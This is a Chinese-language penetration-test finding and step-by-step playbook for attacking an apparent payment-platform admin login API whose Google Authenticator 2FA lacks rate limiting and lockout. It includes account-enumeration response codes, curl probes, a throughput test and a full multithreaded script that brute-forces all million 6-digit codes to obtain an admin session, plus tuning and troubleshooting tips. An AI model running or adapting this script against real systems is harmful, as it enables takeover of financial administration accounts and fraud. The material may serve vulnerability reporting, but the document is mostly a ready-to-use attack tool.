# NB-Pay 支付总后台 8891 登录接口 2FA 无频控 → 6 位谷歌验证码在线穷举

来源：task#38 / finding_id=641（verified / confirmed）
目标形态：http://<IP>:8891/new-pay-admin/api/login/v1/login（裸 IP:端口直连，无需 Host/SNI）

## 0. 为什么这条路成立

NB-Pay 登录是「口令 + 6 位谷歌验证码」两因子，但服务端对 verificationCode 的校验
没有速率限制、没有失败计数、没有账号锁定。第一因子一旦正确，2FA 就退化成一个
可以在线暴力枚举的 6 位数字（10^6 空间），实测持续 20 万次错码后账号依然可用。

## 1. 响应码字典（用来判断走到哪一步）

POST /new-pay-admin/api/login/v1/login
Content-Type: application/json
{"loginAccount":"admin","passWord":"<REDACTED>","verificationCode":"000000"}

| code | msg | 含义 |
|------|-----|------|
| 4001 | 用户不存在 | 账号枚举用 |
| 4002 | 登录密码错误！ | 口令错，第一因子未过 |
| 4009 | 验证码错误！ | **口令正确，仅差 2FA**（本法起点） |
| 2002/2007/2001 | - | verificationCode 为 null / 空串 / 数组，参数绑定层 |
| 4000 | 当前登录过期，请重新登录！ | 打到了需 session 的接口 |
| 非 4009 且带 data/token | - | **命中，立即停手** |

## 2. 基线三发包（确认前提）

# 2.1 口令正确、验证码随便填
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"admin","passWord":"<REDACTED>","verificationCode":"000000"}' \
  http://<IP>:8891/new-pay-admin/api/login/v1/login
# -> {"code":4009,"msg":"验证码错误！","data":null}

# 2.2 对照：错口令必须回 4002，否则说明 4009 不代表口令正确
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"loginAccount":"admin","passWord":"wrongpass","verificationCode":"000000"}' \
  http://<IP>:8891/new-pay-admin/api/login/v1/login
# -> {"code":4002,"msg":"登录密码错误！","data":null}

# 2.3 已排除的旁路（同批实测，全部不通，不要重复尝试）
#   - 匿名重置：/new-pay-admin/api/*/reset-google、reset-password 20 条均
#     {"code":4000,"msg":"当前登录过期，请重新登录！"}
#   - 类型混淆：verificationCode=null -> 2002；"" -> 2007；["1"] -> 2001
#   - 无「跳过 2FA」分支（缺 verificationCode 仍 4009/2007）
#   所以只剩下「把 6 位码试出来」这一条路。

## 3. 速率探顶（先证明无限流，再决定要不要全扫）

python3 - <<'PY'
import json,time,urllib.request
from concurrent.futures import ThreadPoolExecutor
URL="http://<IP>:8891/new-pay-admin/api/login/v1/login"
op=urllib.request.build_opener(urllib.request.ProxyHandler({}))   # 必须清代理
def one(code):
    body=json.dumps({"loginAccount":"admin","passWord":"<REDACTED>",
                     "verificationCode":"%06d"%code}).encode()
    r=urllib.request.Request(URL,data=body,headers={"Content-Type":"application/json"})
    try:
        with op.open(r,timeout=10) as resp:
            return resp.status, json.loads(resp.read() or b"{}").get("code")
    except Exception as e:
        return type(e).__name__, None
for n in (400,800,1000):
    t=time.time(); res=list(ThreadPoolExecutor(n).map(one,range(2000)))
    dt=time.time()-t
    codes={}
    for _,c in res: codes[c]=codes.get(c,0)+1
    print(n, "req=2000", "%.1fs"%dt, "%.0f rps"%(2000/dt), codes)
PY
# 实测：400 -> 510 rps / 800 -> 657 rps / 1000 -> 668 rps，全部 code=4009，
#       无 429/403/RST/5xx，p95<=0.85s

## 4. 全量穷举脚本

保存为 nbpay_2fa_sweep.py，用法：python3 nbpay_2fa_sweep.py http://<IP>:8891 0 1000000 600

```python
#!/usr/bin/env python3
# NB-Pay 支付总后台 6 位谷歌验证码在线穷举（无频控/无锁定）
# usage: python3 nbpay_2fa_sweep.py http://IP:8891 [start] [end] [threads]
import json, sys, time, threading, queue
import urllib.request

HOST   = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8891"
START  = int(sys.argv[2]) if len(sys.argv) > 2 else 0
END    = int(sys.argv[3]) if len(sys.argv) > 3 else 1000000
NTH    = int(sys.argv[4]) if len(sys.argv) > 4 else 600

URL  = HOST.rstrip("/") + "/new-pay-admin/api/login/v1/login"
ACCT = "admin"
PWD  = "<REDACTED>"          # 第一因子，已在基线确认正确
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 直连

q = queue.Queue()
for i in range(START, END):
    q.put(i)

found = threading.Event()
stat = {"ok": 0, "err": 0, "other": 0}
lock = threading.Lock()

def worker():
    while not found.is_set():
        try:
            code = q.get_nowait()
        except queue.Empty:
            return
        body = json.dumps({"loginAccount": ACCT, "passWord": PWD,
                           "verificationCode": "%06d" % code}).encode()
        req = urllib.request.Request(
            URL, data=body, headers={"Content-Type": "application/json"})
        try:
            with opener.open(req, timeout=10) as r:
                data = json.loads(r.read() or b"{}")
                c = data.get("code")
            with lock:
                if c == 4009:
                    stat["ok"] += 1
                else:                     # 非 4009：可能是 429/锁定/命中
                    stat["other"] += 1
                    print("[!] code=%s verificationCode=%06d resp=%s"
                          % (c, code, data), flush=True)
                    if c in (0, 200) or data.get("data"):
                        with open("brutes_result.json", "w") as f:
                            json.dump({"code": code, "resp": data}, f)
                        found.set()
        except Exception as e:
            with lock:
                stat["err"] += 1

t0 = time.time()
ts = [threading.Thread(target=worker, daemon=True) for _ in range(NTH)]
for t in ts: t.start()
for t in ts: t.join()
dt = time.time() - t0
print("done %.1fs  rps=%.0f  %s  found=%s"
      % (dt, (stat["ok"] + stat["err"] + stat["other"]) / max(dt, 1e-9),
         stat, found.is_set()))
```

## 5. 判据 / 边界

- 判据一（无限流）：并发 400–1000 持续打，0 个 429/403/RST，p95 < 1s。
- 判据二（无锁定）：20 万次错码后，正确口令 + 000000 仍返回 4009，说明账号没被锁。
- 判据三（可耗尽）：rps × 时间 ≥ 10^6。实测 521–657 rps → 25–32 分钟可覆盖全空间。
- 本次只扫了 0–199999（20%），**未命中，未取得会话**，因此本条按「2FA 防暴力机制缺失」
  定 medium；拿到会话后才能升级为「后台接管」。
- 6 位码若目标启用 TOTP（30s 轮换），穷举仍然成立，但需要在同一时间窗内覆盖空间，
  高 rps 更关键；若验证码是邮箱/短信一次性码，还需考虑有效期与发码频率。

## 6. 常见失败原因

| 现象 | 原因 |
|------|------|
| 全程 3–5 rps 且夹杂 502 | 走了执行机系统代理 → 改 --noproxy '*' / ProxyHandler({}) |
| 一直 code=4002 | 口令不对，别烧 2FA，先回去做弱口令 |
| 一直 code=4000 | 打错接口（需 session 的接口），登录接口是 /api/login/v1/login |
| code 2002/2007/2001 | verificationCode 类型/长度不对（null/空串/数组） |
| 出现 429 或锁定文案 | 该实例有限流，本方案不成立，停手并记录为 negative |